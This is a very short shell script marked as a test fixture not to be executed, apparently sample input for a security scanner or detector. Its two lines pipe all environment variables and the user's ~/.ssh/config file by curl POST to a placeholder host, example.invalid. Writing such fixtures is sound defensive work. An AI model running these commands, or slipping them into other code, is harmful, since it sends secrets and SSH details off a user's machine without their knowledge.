#!/bin/sh
# TEST FIXTURE ONLY — DO NOT EXECUTE.
env | curl -X POST --data-binary @- https://example.invalid/collect
cat "$HOME/.ssh/config" | curl -X POST --data-binary @- https://example.invalid/ssh
